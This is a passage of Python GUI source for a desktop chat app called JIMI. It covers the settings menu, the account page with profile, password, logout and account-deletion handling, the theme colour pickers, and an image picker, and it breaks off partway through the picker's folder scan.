    _set_pack_content_margins(profile, left=20, top=16, right=20, bottom=16)
    profile.pack(fill="x", pady=(0, 8))
    avatar = customtkinter.CTkLabel(profile, text="", width=58, height=58)
    avatar.pack(side="left", padx=(0, 16))
    set_remote_avatar(avatar, CURRENT_AVATAR, 58, CURRENT_NICKNAME)
    details = customtkinter.CTkFrame(profile, fg_color="transparent")
    details.pack(side="left", fill="both", expand=True)
    customtkinter.CTkLabel(details, text=CURRENT_NICKNAME or CURRENT_PHONE, anchor="w",
                           font=("Microsoft YaHei", 19, "bold"), text_color=COLOR_TEXT_MAIN).pack(fill="x")
    customtkinter.CTkLabel(details, text=f"账号 {CURRENT_PHONE}", anchor="w",
                           font=FONT_SUB, text_color=COLOR_TEXT_SUB).pack(fill="x")

    def show_account_tool(tool):
        if not CURRENT_PHONE:
            return
        request = desktop_request_for(CURRENT_PHONE, DESKTOP_SESSION)
        if tool == "plus":
            open_plus(root, CURRENT_PHONE, request)
        elif tool == "feedback":
            open_feedback(root, CURRENT_PHONE, request, token=DESKTOP_LOGIN.get("feedback_token", ""))
        elif tool == "policies":
            show_policies(root, CURRENT_PHONE, request)
        elif tool == "personalization" and desktop_personalization is not None:
            phone = CURRENT_PHONE
            show_desktop_personalization(root, desktop_personalization,
                                         lambda dialog: show_policies(dialog, phone, request))
        elif tool == "appeal":
            show_appeals(root, CURRENT_PHONE, DESKTOP_LOGIN, request)
        elif tool == "search_preferences":
            session = DESKTOP_SESSION
            DesktopLibrary(USER_DATA_DIR, CURRENT_PHONE).show_search_preferences(
                root, still_current=lambda: DESKTOP_SESSION is session)
        elif tool == "ai_model":
            open_desktop_ai_preferences()
        elif tool == "favorites":
            session = DESKTOP_SESSION
            DesktopLibrary(USER_DATA_DIR, CURRENT_PHONE).show_favorites(
                root, still_current=lambda: DESKTOP_SESSION is session)
        elif tool == "edition_switch":
            switch_desktop_edition()
        elif tool == "functions":
            open_desktop_function_library()

    entries = [
        ("账号", "头像、昵称、密码与账号管理", account_frame, "account"),
        ("外观", "设置按钮和交互区域的主题颜色", appearance_frame, "appearance"),
        ("搜索偏好", "选择联网搜索引擎", None, "search_preferences"),
        ("增强个性化推荐", "管理推荐和聊天分析权限", None, "personalization"),
        ("AI 模型", "选择模型并查看可用额度", None, "ai_model"),
        ("搜索记录", "浏览和管理本机的搜索记录", history_frame, "history"),
        ("收藏", "查看本机保存的搜索结果", None, "favorites"),
        ("功能管理", "下载、打开和卸载小功能", None, "functions"),
        ("用户协议与隐私政策", "查看当前发布版本", None, "policies"),
        ("意见与反馈", "提交反馈和查看处理结果", None, "feedback"),
    ]
    if DESKTOP_LOGIN.get("account_ban"):
        entries.append(("封禁申诉", "查看封禁原因与申诉进度", None, "appeal"))
    entries.append(("切换至 JIMI Oxygen", "", None, "edition_switch"))
    entries.append(("JIMI Plus", "查看会员状态与订阅", None, "plus"))

    for title, subtitle, target, key in entries:
        card = customtkinter.CTkFrame(menu, fg_color=COLOR_CARD_GLASS, corner_radius=19, border_width=1,
                                      border_color=COLOR_BORDER, height=66)
        card.pack(fill="x", pady=5)
        card.pack_propagate(False)
        if target is not None:
            settings_entry_cards[target] = card
        desktop_feature_widgets.append((key, card))
        text_area = customtkinter.CTkFrame(card, fg_color="transparent")
        text_area.pack(side="left", fill="both", expand=True, padx=20, pady=8)
        title_label = customtkinter.CTkLabel(text_area, text=title, font=("Microsoft YaHei", 15, "bold"),
                                             text_color=COLOR_TEXT_MAIN, anchor="w")
        title_label.pack(fill="x")
        subtitle_label = customtkinter.CTkLabel(text_area, text=subtitle, font=FONT_SUB,
                                                text_color=COLOR_TEXT_SUB, anchor="w")
        if subtitle:
            subtitle_label.pack(fill="x", pady=(1, 0))
        if key == "edition_switch":
            edition_switch_title, edition_switch_card = title_label, card
        def open_card(_event=None, page=target, source=card, feature=key):
            if desktop_feature_enabled(feature):
                if page is not None:
                    navigate_to(page, source_widget=source)
                else:
                    show_account_tool(feature)
        for clickable in (card, text_area, title_label, subtitle_label):
            clickable.bind("<Button-1>", open_card)
        enter_button = customtkinter.CTkButton(
            card, text="›", width=40, height=36, corner_radius=12, font=FONT_BTN,
            fg_color="transparent", hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_BLUE_BTN)
        enter_button.configure(command=lambda open_entry=open_card, source=enter_button: open_entry(source=source))
        if target is not None:
            settings_entry_buttons[target] = enter_button
        enter_button.pack(side="right", padx=18)

    customtkinter.CTkLabel(menu, text=f"JIMI · {BUILTIN_APP_VERSION}", font=FONT_SUB,
                           text_color=COLOR_TEXT_SUB, anchor="center").pack(fill="x", pady=(4, 10))


# 桌面审阅：账号页把头像、昵称、改密及退出/注销集中呈现；请求线程回调仍共享全局当前账号，需要单独审视切号时序。
def build_account_frame():
    global account_status_lbl, account_avatar_lbl, account_name_lbl
    header = customtkinter.CTkFrame(account_frame, fg_color="transparent")
    _set_pack_content_margins(header)
    header.pack(fill="x", padx=30, pady=(18, 8))
    customtkinter.CTkButton(header, text="返回", width=70, height=36, fg_color="transparent",
                            hover_color=COLOR_BG_BASE, text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(mine_frame)).pack(side="left")
    customtkinter.CTkLabel(header, text="账号", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(
        side="left", expand=True, padx=(0, 70))
    account_status_lbl = customtkinter.CTkLabel(account_frame, text="", font=FONT_SUB, height=18)
    account_status_lbl.pack(fill="x", padx=35)

    scroll = customtkinter.CTkScrollableFrame(account_frame, fg_color="transparent")
    _set_pack_content_margins(scroll, left=24, top=2, right=24, bottom=20)
    scroll.pack(fill="both", expand=True, padx=30, pady=(4, 20))

    avatar_card = customtkinter.CTkFrame(scroll, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                         border_color=COLOR_BORDER)
    _set_pack_content_margins(avatar_card, left=18, top=14, right=18, bottom=14)
    avatar_card.pack(fill="x", padx=5, pady=8)
    account_avatar_lbl = customtkinter.CTkLabel(avatar_card, text="", width=72, height=72)
    account_avatar_lbl.pack(side="left", padx=(0, 18))
    set_remote_avatar(account_avatar_lbl, CURRENT_AVATAR, 72, CURRENT_NICKNAME)
    avatar_text = customtkinter.CTkFrame(avatar_card, fg_color="transparent")
    avatar_text.pack(side="left", fill="x", expand=True)
    account_name_lbl = customtkinter.CTkLabel(avatar_text, text=CURRENT_NICKNAME or CURRENT_PHONE,
                                              font=("Microsoft YaHei", 17, "bold"),
                                              text_color=COLOR_TEXT_MAIN, anchor="w")
    account_name_lbl.pack(fill="x")
    customtkinter.CTkLabel(avatar_text, text=f"账号：{CURRENT_PHONE}", font=FONT_SUB,
                           text_color=COLOR_TEXT_SUB, anchor="w").pack(fill="x", pady=(4, 0))
    customtkinter.CTkButton(avatar_card, text="修改头像", width=92, height=36, corner_radius=8, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=choose_account_avatar).pack(side="right")

    name_card = customtkinter.CTkFrame(scroll, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                       border_color=COLOR_BORDER)
    _set_pack_content_margins(name_card, left=20, top=16, right=20, bottom=16)
    name_card.pack(fill="x", padx=5, pady=8)
    customtkinter.CTkLabel(name_card, text="修改昵称", font=FONT_BTN, text_color=COLOR_TEXT_MAIN).pack(
        anchor="w", pady=(0, 8))
    name_row = customtkinter.CTkFrame(name_card, fg_color="transparent")
    name_row.pack(fill="x")
    name_entry = customtkinter.CTkEntry(name_row, placeholder_text="输入新昵称", height=40,
                                        fg_color=COLOR_INPUT_BG, text_color=COLOR_TEXT_MAIN,
                                        placeholder_text_color=COLOR_TEXT_SUB, border_color=COLOR_BORDER)
    name_entry.pack(side="left", fill="x", expand=True, padx=(0, 10))

    def change_name():
        new_name = name_entry.get().strip()
        if not new_name:
            show_inline_status(account_status_lbl, "昵称不能为空", True)
            return

        def _task():
            try:
                data = requests.post(f"{DESKTOP_API_URL}/api/change_nickname",
                                     json={"phone": CURRENT_PHONE, "new_nickname": new_name}, timeout=8).json()
                if data.get("status") != "success":
                    raise RuntimeError(data.get("msg", "修改失败"))
                def _done():
                    global CURRENT_NICKNAME
                    CURRENT_NICKNAME = new_name
                    account_name_lbl.configure(text=new_name)
                    name_entry.delete(0, "end")
                    show_inline_status(account_status_lbl, "昵称已更新")
                    refresh_friends_list()
                root.after(0, _done)
            except Exception as exc:
                root.after(0, lambda error=str(exc): show_inline_status(account_status_lbl, error, True))
        threading.Thread(target=_task, daemon=True).start()

    customtkinter.CTkButton(name_row, text="应用", width=76, height=40, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=change_name).pack(side="right")

    pwd_card = customtkinter.CTkFrame(scroll, fg_color=COLOR_BG_BASE, corner_radius=12, border_width=1,
                                      border_color=COLOR_BORDER)
    _set_pack_content_margins(pwd_card, left=20, top=16, right=20, bottom=16)
    pwd_card.pack(fill="x", padx=5, pady=8)
    customtkinter.CTkLabel(pwd_card, text="修改密码", font=FONT_BTN, text_color=COLOR_TEXT_MAIN).pack(
        anchor="w", pady=(0, 8))
    pwd_row = customtkinter.CTkFrame(pwd_card, fg_color="transparent")
    pwd_row.pack(fill="x")
    old_entry = customtkinter.CTkEntry(pwd_row, placeholder_text="当前密码", show="*", width=150, height=40,
                                       fg_color=COLOR_INPUT_BG, text_color=COLOR_TEXT_MAIN,
                                       placeholder_text_color=COLOR_TEXT_SUB, border_color=COLOR_BORDER)
    old_entry.pack(side="left", padx=(0, 8))
    new_entry = customtkinter.CTkEntry(pwd_row, placeholder_text="新密码", show="*", height=40,
                                       fg_color=COLOR_INPUT_BG, text_color=COLOR_TEXT_MAIN,
                                       placeholder_text_color=COLOR_TEXT_SUB, border_color=COLOR_BORDER)
    new_entry.pack(side="left", fill="x", expand=True, padx=(0, 8))

    def change_password():
        old_pwd, new_pwd = old_entry.get().strip(), new_entry.get().strip()
        if not old_pwd or not new_pwd:
            show_inline_status(account_status_lbl, "当前密码和新密码都必须填写", True)
            return
        def changed():
            old_entry.delete(0, "end")
            new_entry.delete(0, "end")
            show_inline_status(account_status_lbl, "密码已更新")
        change_desktop_password(old_pwd, new_pwd, changed, lambda msg: show_inline_status(account_status_lbl, msg, True))

    customtkinter.CTkButton(pwd_row, text="提交", width=76, height=40, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=change_password).pack(side="right")

    actions = customtkinter.CTkFrame(scroll, fg_color="transparent")
    actions.pack(fill="x", pady=14)
    customtkinter.CTkButton(actions, text="退出账号", width=180, height=42, font=FONT_BTN,
                            fg_color=COLOR_BG_BASE, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_TEXT_MAIN,
                            border_width=1, border_color=COLOR_BORDER, command=logout_from_account).pack(pady=6)
    customtkinter.CTkButton(actions, text="注销账户", width=180, height=42, font=FONT_BTN,
                            fg_color="transparent", hover_color=COLOR_DANGER_HOVER, text_color="#EF4444",
                            border_width=1, border_color="#EF4444",
                            command=lambda: show_delete_account_card(scroll, old_entry)).pack(pady=6)


# 退出先清除持久化凭据，再使账号关联的回调失效。
def logout_from_account():
    global CURRENT_PHONE, CURRENT_NICKNAME, CURRENT_AVATAR
    global DESKTOP_SESSION, DESKTOP_LOGIN, DESKTOP_FLAGS
    global desktop_private_chat, desktop_ai_service, desktop_ai_pending, desktop_ai_context_files, desktop_ai_origin
    global desktop_personalization
    global active_chat_friend_phone, active_chat_friend_nickname, active_chat_cache_key, active_group_info
    global contact_structure_signature
    global current_frame, is_animating, animation_state, pending_frame, pending_source_widget
    global active_nav_button, page_cache_ready, main_app_ready
    try:
        desktop_login_store.forget()
    except OSError:
        QMessageBox.warning(root, "退出账号", "无法清除本机的登录信息，请检查用户目录的写入权限后重试")
        return
    if desktop_private_chat is not None:
        desktop_private_chat.close()
        desktop_private_chat = None
    if desktop_personalization is not None:
        desktop_personalization.stop()
        desktop_personalization = None
    desktop_ai_service = None
    desktop_ai_pending = desktop_ai_origin = None
    desktop_ai_context_files = []
    for key in ("desktop_feed", "desktop_life"):
        view = globals().get(key + "_view")
        if view is not None and _widget_exists(globals().get(key + "_frame")):
            view.deactivate()
            globals()[key + "_view"] = None
    CURRENT_PHONE = CURRENT_NICKNAME = CURRENT_AVATAR = ""
    DESKTOP_SESSION = None
    DESKTOP_LOGIN = {}
    DESKTOP_FLAGS = normalize_flags(None)
    desktop_feature_widgets.clear()
    for dialog in root.findChildren(QDialog):
        dialog.close()
    active_chat_friend_phone = active_chat_friend_nickname = None
    active_chat_cache_key = None
    active_group_info = None
    group_detail_cache.clear()
    group_detail_loading.clear()
    chat_view_cache.clear()
    prefetched_chat_messages.clear()
    prefetch_requested_keys.clear()
    contact_cache["friends"].clear()
    contact_cache["groups"].clear()
    contact_badge_hosts.clear()
    contact_structure_signature = ""
    state = animation_state
    if isinstance(state, dict) and state.get("after_job") is not None:
        try:
            root.after_cancel(state["after_job"])
        except Exception:
            pass
    is_animating = False
    animation_state = None
    pending_frame = None
    pending_source_widget = None
    current_frame = None
    active_nav_button = None
    page_cache_ready = False
    main_app_ready = False
    nav_buttons.clear()
    page_positions.clear()
    nav_page_map.clear()
    page_transition_sources.clear()
    if _widget_exists(globals().get("sidebar")):
        sidebar_host = sidebar.parentWidget()
        if _widget_exists(sidebar_host):
            sidebar_host.destroy()
    if _widget_exists(globals().get("main_container")):
        main_container.destroy()
    show_auth_frame()
    update_server_status_ui()
    root.after(80, lambda: [entry_nickname.configure(state="normal"), entry_phone.configure(state="normal"),
                            entry_pwd.configure(state="normal"), btn_login.configure(state="normal"),
                            btn_reg.configure(state="normal"),
                            auth_status_lbl.configure(text="账号已退出", text_color="#10B981")])


def show_delete_account_card(parent, current_password_entry):
    existing = getattr(show_delete_account_card, "card", None)
    if existing is not None and existing.winfo_exists():
        existing.destroy()
    card = customtkinter.CTkFrame(parent, fg_color=("#FEF2F2", "#3A252A"), corner_radius=12, border_width=1,
                                  border_color=("#FCA5A5", "#7F1D1D"))
    show_delete_account_card.card = card
    card.pack(fill="x", padx=5, pady=8)
    customtkinter.CTkLabel(card, text="确认注销账户？此操作会删除账号、好友和群聊关系。",
                           font=FONT_MAIN, text_color=("#991B1B", "#FECACA"), wraplength=520).pack(
        padx=18, pady=(16, 10))
    row = customtkinter.CTkFrame(card, fg_color="transparent")
    row.pack(pady=(0, 14))
    customtkinter.CTkButton(row, text="取消", width=90, fg_color=COLOR_INPUT_BG, hover_color=COLOR_HOVER_SURFACE,
                            text_color=COLOR_TEXT_MAIN, border_width=1, border_color=COLOR_BORDER,
                            command=card.destroy).pack(side="left", padx=5)
    phone, session = CURRENT_PHONE, DESKTOP_SESSION
    confirm = customtkinter.CTkButton(row, text="确认注销", width=100, fg_color="#EF4444", hover_color="#DC2626",
        command=lambda: delete_account_confirmed(confirm, current_password_entry, phone, session))
    confirm.pack(side="left", padx=5)


# Only use a password the user entered in this interaction, never a saved auto-login credential.
def delete_account_confirmed(confirm, password_entry, phone, session):
    from jimi_server_connection import DIRECT_SERVER_URL, LEGACY_SERVER_URL
    if DESKTOP_SESSION is not session or not phone or not _widget_exists(confirm) or not confirm.isEnabled():
        return
    endpoint = DIRECT_SERVER_URL if DESKTOP_API_URL == LEGACY_SERVER_URL else DESKTOP_API_URL
    if not endpoint.startswith("https://"):
        show_inline_status(account_status_lbl, "请连接 HTTPS 服务端后再注销账号", True)
        return
    password = password_entry.get()
    if not password:
        password, accepted = QInputDialog.getText(
            root, "确认注销账号", f"请输入账号 {phone} 的当前密码", QLineEdit.EchoMode.Password)
        if DESKTOP_SESSION is not session or not accepted or not password or not _widget_exists(confirm):
            return
    password_entry.clear()
    confirm.configure(state="disabled")
    request = desktop_request_for(phone, session, base_url=endpoint)

    def retry(message):
        if _widget_exists(confirm):
            confirm.configure(state="normal")
            show_inline_status(account_status_lbl, message, True)

    def _task():
        try:
            data = request("POST", "/api/delete_account", json={"phone": phone, "password": password},
                           timeout=10).json()
            if isinstance(data, dict) and data.get("status") == "success":
                after_desktop_session(session, logout_from_account)
            else:
                after_desktop_session(session, lambda: retry("注销未完成，请确认当前账号密码后重试"))
        except (requests.RequestException, RuntimeError, ValueError):
            after_desktop_session(session, lambda: retry("无法确认注销结果，请检查连接后重新登录核对"))
    threading.Thread(target=_task, daemon=True).start()


# 桌面审阅：外观页先暂存候选色，再显式应用并持久化；选择色块与实际全局主题状态分别维护。
def build_appearance_frame():
    global appearance_mode_var, appearance_mode_lbl, appearance_color_status_lbl, notice_color_status_lbl
    global PENDING_THEME_COLOR, PENDING_NOTICE_COLOR
    PENDING_THEME_COLOR = COLOR_BLUE_BTN
    PENDING_NOTICE_COLOR = COLOR_NOTICE_BADGE
    header = customtkinter.CTkFrame(appearance_frame, fg_color="transparent")
    _set_pack_content_margins(header)
    header.pack(fill="x", padx=30, pady=(20, 10))
    customtkinter.CTkButton(header, text="返回", width=70, height=36,
                            fg_color="transparent", hover_color=COLOR_BG_BASE,
                            text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(mine_frame)).pack(side="left")
    customtkinter.CTkLabel(header, text="外观", font=FONT_TITLE, text_color=COLOR_TEXT_MAIN).pack(
        side="left", expand=True, padx=(0, 70))
    content = customtkinter.CTkScrollableFrame(appearance_frame, fg_color="transparent")
    _set_pack_content_margins(content, left=24, top=2, right=24, bottom=20)
    content.pack(fill="both", expand=True, padx=30, pady=(0, 18))

    def choose_style():
        identifiers = tuple(DESKTOP_STYLES)
        names = tuple(DESKTOP_STYLES.values())
        name, accepted = QInputDialog.getItem(root, "界面风格", "选择外观", list(names),
                                              identifiers.index(DESKTOP_STYLE), False)
        if accepted:
            apply_desktop_style(identifiers[names.index(name)])
            style_button.configure(text=f"界面风格　{DESKTOP_STYLES[DESKTOP_STYLE]}")

    style_button = customtkinter.CTkButton(
        content, text=f"界面风格　{DESKTOP_STYLES[DESKTOP_STYLE]}", height=46, corner_radius=16,
        fg_color=COLOR_CARD_GLASS, hover_color=COLOR_HOVER_SURFACE, text_color=COLOR_TEXT_MAIN,
        font=FONT_BTN, command=choose_style)
    style_button.pack(fill="x", padx=5, pady=(8, 2))
    mode_card = customtkinter.CTkFrame(content, fg_color=COLOR_BG_BASE, corner_radius=14, border_width=1,
                                       border_color=COLOR_BORDER)
    _set_pack_content_margins(mode_card, left=20, top=15, right=20, bottom=15)
    mode_card.pack(fill="x", padx=5, pady=(8, 12))
    mode_text = customtkinter.CTkFrame(mode_card, fg_color="transparent")
    mode_text.pack(side="left", fill="x", expand=True)
    customtkinter.CTkLabel(mode_text, text="深色模式", font=("Microsoft YaHei", 16, "bold"),
                           text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x")
    appearance_mode_lbl = customtkinter.CTkLabel(
        mode_text, text="使用黑灰色背景与浅色文字" if APPEARANCE_MODE == "dark" else "当前使用浅色外观",
        font=FONT_SUB, text_color=COLOR_TEXT_SUB, anchor="w")
    appearance_mode_lbl.pack(fill="x", pady=(4, 0))
    appearance_mode_var = StringVar(value="1" if APPEARANCE_MODE == "dark" else "0")

    def toggle_dark_mode():
        mode = "dark" if appearance_mode_var.get() == "1" else "light"
        apply_appearance_mode(mode)
        appearance_mode_lbl.configure(
            text="使用黑灰色背景与浅色文字" if mode == "dark" else "当前使用浅色外观")

    customtkinter.CTkSwitch(mode_card, text="", variable=appearance_mode_var, onvalue="1", offvalue="0",
                            width=54, progress_color=COLOR_BLUE_BTN, command=toggle_dark_mode).pack(
        side="right")

    customtkinter.CTkLabel(content, text="主题颜色", font=("Microsoft YaHei", 16, "bold"),
                           text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x", padx=8, pady=(4, 2))
    customtkinter.CTkLabel(content, text="色块保持固定颜色，边框表示当前选择",
                           font=FONT_SUB, text_color=COLOR_TEXT_SUB, anchor="w").pack(fill="x", padx=8,
                                                                                      pady=(0, 8))
    palette = customtkinter.CTkFrame(content, fg_color=COLOR_BG_BASE, corner_radius=16,
                                     border_width=1, border_color=COLOR_BORDER)
    _set_pack_content_margins(palette, left=18, top=18, right=18, bottom=18)
    palette.pack(padx=5, pady=4, fill="x")
    colors = [
        "#2563EB", "#1D4ED8", "#3B82F6", "#0EA5E9", "#0284C7", "#0891B2", "#06B6D4", "#14B8A6",
        "#059669", "#10B981", "#16A34A", "#22C55E", "#65A30D", "#84CC16", "#CA8A04", "#EAB308",
        "#EA580C", "#F97316", "#DC2626", "#EF4444", "#E11D48", "#DB2777", "#C026D3", "#A855F7",
        "#7C3AED", "#6D28D9", "#4F46E5", "#6366F1", "#475569", "#64748B", "#78716C", "#A8A29E"
    ]
    grid = customtkinter.CTkFrame(palette, fg_color="transparent")
    grid.pack()
    custom_entry_holder = [None]

    def stage_theme_color(color):
        global PENDING_THEME_COLOR
        PENDING_THEME_COLOR = _normalize_hex_color(color, COLOR_BLUE_BTN)
        if custom_entry_holder[0] is not None:
            custom_entry_holder[0].clear()
        appearance_color_status_lbl.configure(
            text=f"已选择：{PENDING_THEME_COLOR}，点击应用颜色后生效", text_color=COLOR_TEXT_SUB)
        refresh_palette_selection()

    palette_swatch_buttons.clear()
    for index, color in enumerate(colors):
        swatch = customtkinter.CTkButton(grid, text="", width=48, height=42, corner_radius=10, fg_color=color,
                                         hover_color=_hover_color(color), border_width=0,
                                         command=lambda c=color: stage_theme_color(c))
        swatch._is_palette_swatch = True
        swatch._palette_color = color
        palette_swatch_buttons.append(swatch)
        swatch.grid(row=index // 8, column=index % 8, padx=5, pady=5)
    refresh_palette_selection()

    custom_row = customtkinter.CTkFrame(content, fg_color="transparent")
    custom_row.pack(pady=16)
    custom_entry = customtkinter.CTkEntry(custom_row, placeholder_text="2563EB 或 #2563EB", width=180, height=40,
                                          border_color=COLOR_BORDER)
    custom_entry_holder[0] = custom_entry
    custom_entry.pack(side="left", padx=8)
    appearance_color_status_lbl = customtkinter.CTkLabel(content, text=f"当前颜色：{COLOR_BLUE_BTN}",
                                                          font=FONT_SUB, text_color=COLOR_TEXT_SUB)
    appearance_color_status_lbl.pack(pady=(0, 8))
    def apply_custom():
        global PENDING_THEME_COLOR
        typed_value = custom_entry.get().strip()
        if typed_value:
            value = _validated_hex_color(typed_value)
            if value is None:
                show_inline_status(appearance_color_status_lbl, "请输入颜色，例如 2563EB 或 #2563EB", True)
                return
            PENDING_THEME_COLOR = value
        choose_palette_color(PENDING_THEME_COLOR)
    customtkinter.CTkButton(custom_row, text="应用颜色", width=100, height=40, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=apply_custom).pack(side="left", padx=8)

    notice_card = customtkinter.CTkFrame(content, fg_color=COLOR_BG_BASE, corner_radius=16,
                                         border_width=1, border_color=COLOR_BORDER)
    _set_pack_content_margins(notice_card, left=18, top=16, right=18, bottom=14)
    notice_card.pack(padx=5, pady=(18, 8), fill="x")
    customtkinter.CTkLabel(notice_card, text="消息提示圆点", font=("Microsoft YaHei", 16, "bold"),
                           text_color=COLOR_TEXT_MAIN, anchor="w").pack(fill="x", pady=(0, 2))
    customtkinter.CTkLabel(notice_card, text="用于好友未读消息数量和群聊 @ 提醒数量",
                           font=FONT_SUB, text_color=COLOR_TEXT_SUB, anchor="w").pack(
        fill="x", pady=(0, 10))
    notice_colors = [
        "#EF4444", "#F97316", "#EAB308", "#22C55E", "#14B8A6", "#06B6D4", "#3B82F6", "#6366F1",
        "#8B5CF6", "#A855F7", "#D946EF", "#EC4899", "#F43F5E", "#64748B", "#78716C", "#111827"
    ]
    notice_grid = customtkinter.CTkFrame(notice_card, fg_color="transparent")
    notice_grid.pack(pady=4)
    notice_custom_entry_holder = [None]

    def stage_notice_color(color):
        global PENDING_NOTICE_COLOR
        PENDING_NOTICE_COLOR = _normalize_hex_color(color, COLOR_NOTICE_BADGE)
        if notice_custom_entry_holder[0] is not None:
            notice_custom_entry_holder[0].clear()
        notice_color_status_lbl.configure(
            text=f"已选择：{PENDING_NOTICE_COLOR}，点击应用提示色后生效", text_color=COLOR_TEXT_SUB)
        refresh_palette_selection()

    notice_palette_swatch_buttons.clear()
    for index, color in enumerate(notice_colors):
        swatch = customtkinter.CTkButton(notice_grid, text="", width=48, height=38, corner_radius=10,
                                         fg_color=color, hover_color=_hover_color(color), border_width=0,
                                         command=lambda c=color: stage_notice_color(c))
        swatch._is_palette_swatch = True
        swatch._palette_color = color
        notice_palette_swatch_buttons.append(swatch)
        swatch.grid(row=index // 8, column=index % 8, padx=5, pady=5)
    notice_custom_row = customtkinter.CTkFrame(notice_card, fg_color="transparent")
    notice_custom_row.pack(pady=(8, 6))
    notice_custom_entry = customtkinter.CTkEntry(notice_custom_row, placeholder_text="EF4444 或 #EF4444",
                                                 width=180, height=40, border_color=COLOR_BORDER)
    notice_custom_entry_holder[0] = notice_custom_entry
    notice_custom_entry.pack(side="left", padx=8)

    def apply_notice_custom():
        global PENDING_NOTICE_COLOR
        typed_value = notice_custom_entry.get().strip()
        if typed_value:
            value = _validated_hex_color(typed_value)
            if value is None:
                show_inline_status(notice_color_status_lbl, "请输入颜色，例如 EF4444 或 #EF4444", True)
                return
            PENDING_NOTICE_COLOR = value
        choose_notice_color(PENDING_NOTICE_COLOR)

    customtkinter.CTkButton(notice_custom_row, text="应用提示色", width=110, height=40, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=apply_notice_custom).pack(side="left", padx=8)
    notice_color_status_lbl = customtkinter.CTkLabel(notice_card, text=f"当前提示色：{COLOR_NOTICE_BADGE}",
                                                      font=FONT_SUB, text_color=COLOR_TEXT_SUB)
    notice_color_status_lbl.pack()
    refresh_palette_selection()


def choose_palette_color(color):
    global PENDING_THEME_COLOR
    PENDING_THEME_COLOR = _normalize_hex_color(color, COLOR_BLUE_BTN)
    apply_theme_color(PENDING_THEME_COLOR)
    if "appearance_color_status_lbl" in globals() and appearance_color_status_lbl.winfo_exists():
        appearance_color_status_lbl.configure(text=f"已应用主题颜色：{COLOR_BLUE_BTN}", text_color=COLOR_BLUE_BTN)
    root.update_idletasks()


def choose_notice_color(color):
    global PENDING_NOTICE_COLOR
    PENDING_NOTICE_COLOR = _normalize_hex_color(color, COLOR_NOTICE_BADGE)
    apply_notice_color(PENDING_NOTICE_COLOR)
    if "notice_color_status_lbl" in globals() and notice_color_status_lbl.winfo_exists():
        notice_color_status_lbl.configure(text=f"已应用提示色：{COLOR_NOTICE_BADGE}", text_color=COLOR_NOTICE_BADGE)
    root.update_idletasks()


def build_media_picker_frame():
    global media_picker_title_lbl, media_picker_scroll, media_picker_status_lbl, media_picker_return_frame
    media_picker_return_frame = mine_frame
    header = customtkinter.CTkFrame(media_picker_frame, fg_color="transparent")
    _set_pack_content_margins(header)
    header.pack(fill="x", padx=30, pady=(18, 8))
    customtkinter.CTkButton(header, text="返回", width=70, fg_color="transparent", hover_color=COLOR_BG_BASE,
                            text_color=COLOR_BLUE_BTN, font=FONT_BTN,
                            command=lambda: navigate_to(media_picker_return_frame)).pack(side="left")
    media_picker_title_lbl = customtkinter.CTkLabel(header, text="选择图片", font=FONT_TITLE,
                                                    text_color=COLOR_TEXT_MAIN)
    media_picker_title_lbl.pack(side="left", expand=True)
    customtkinter.CTkButton(header, text="浏览文件夹", width=96, height=34, font=FONT_BTN,
                            fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER,
                            command=lambda: open_media_picker(media_picker_callback,
                                                              media_picker_title_lbl.cget("text"),
                                                              media_picker_return_frame)).pack(side="right")
    media_picker_status_lbl = customtkinter.CTkLabel(media_picker_frame, text="", font=FONT_SUB,
                                                     text_color=COLOR_TEXT_SUB)
    media_picker_status_lbl.pack(fill="x", padx=30, pady=(0, 5))
    media_picker_scroll = customtkinter.CTkScrollableFrame(media_picker_frame, fg_color="transparent")
    media_picker_scroll.pack(fill="both", expand=True, padx=25, pady=(0, 20))


# 桌面审阅：媒体选择页扫描用户常用目录并限制最多 80 张候选图；上限限制结果数量，不能限制递归遍历耗时。
def open_media_picker(callback, title="选择图片", return_frame=None):
    global media_picker_callback, media_picker_return_frame
    media_picker_callback = callback
    media_picker_return_frame = return_frame or current_frame
    media_picker_title_lbl.configure(text=title)

    # 文件选择器是系统原生文件夹界面；应用自身仍不使用独立提示弹窗。
    try:
        selected = filedialog.askopenfilename(
            parent=root,
            title=title,
            filetypes=[("图片文件", "*.png *.jpg *.jpeg *.gif *.webp"), ("所有文件", "*.*")]
        )
        if selected:
            selected = os.path.abspath(os.path.normpath(selected))
            if not os.path.isfile(selected):
                raise OSError("选择的图片文件不存在")
            suffix = Path(selected).suffix.lower()
            if suffix not in {".png", ".jpg", ".jpeg", ".gif", ".webp"}:
                raise OSError("仅支持 PNG、JPG、GIF 或 WEBP 图片")
            callback(selected)
        return
    except Exception as exc:
        media_picker_status_lbl.configure(text=f"系统文件选择器不可用：{exc}，已切换到应用内图片页")

    # 极少数系统无法打开原生选择器时，保留应用内图片浏览页作为降级方案。
    for child in media_picker_scroll.winfo_children():
        child.destroy()
    media_picker_status_lbl.configure(text="正在读取本机常用图片目录...")
    navigate_to(media_picker_frame)

    def _scan():
        roots = []
        user_home = Path(os.environ.get("USERPROFILE") or Path.home())
        for folder in (user_home / "Pictures", user_home / "Desktop", user_home / "Downloads", Path(APP_DIR)):
            if folder.exists() and folder not in roots:
                roots.append(folder)
        paths = []
        extensions = {".png", ".jpg", ".jpeg", ".gif", ".webp"}
        for folder in roots:
            try:
                for path in folder.rglob("*"):
                    if path.is_file() and path.suffix.lower() in extensions:
                        paths.append(path)
                        if len(paths) >= 80:
                            break
